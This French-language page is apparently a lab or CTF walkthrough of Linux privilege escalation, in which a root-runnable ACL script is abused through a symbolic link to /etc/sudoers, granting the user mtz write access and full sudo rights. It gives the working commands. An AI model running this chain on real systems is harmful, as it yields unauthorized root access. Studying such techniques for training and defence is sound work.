---
icon: terminal
---

# Sudo ACL / lien symbolique - Élévation de privilèges Linux

En exécutant la commande `sudo -l`, on découvre que nous avons la possibilité d'exécuter un script en tant que **root**.

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/image (2252).png" alt=""><figcaption></figcaption></figure>

Ce script Bash modifie les permissions d'accès d'un utilisateur sur un fichier spécifique en utilisant les ACL, après avoir vérifié la validité du chemin et que la cible est bien un fichier.

<figure><img src="../../.gitbook/assets/image (2246).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2247).png" alt=""><figcaption></figcaption></figure>

Finalement, accordons à l'utilisateur mtz les droits de lecture et écriture sur le fichier

```bash
sudo /opt/acl.sh mtz rw /etc/sudoers
```

Une erreur se produit car le fichier doit être situé dans notre répertoire `/home/mtz`

<figure><img src="../../.gitbook/assets/image (2248).png" alt="" width="535"><figcaption></figcaption></figure>

Pour résoudre une solution de contournement pourrait être de créer un lien symbolique d'un fichier système vers le répertoire `/home/mtz/` et d'exécuter le script sur ce lien.

```bash
ln -s /etc/sudoers /home/mtz/sudoers_link
sudo /opt/acl.sh mtz rw /home/mtz/sudoers_link
```

<figure><img src="../../.gitbook/assets/image (2249).png" alt=""><figcaption></figcaption></figure>

Nous devons modifier le fichier "sudoers\_link", ce qui mettra à jour le fichier sudoers, pour donner tous les droits à l'utilisateur mtz.

```bash
mtz ALL=(ALL:ALL) ALL
```

<figure><img src="../../.gitbook/assets/image (2250).png" alt=""><figcaption></figcaption></figure>
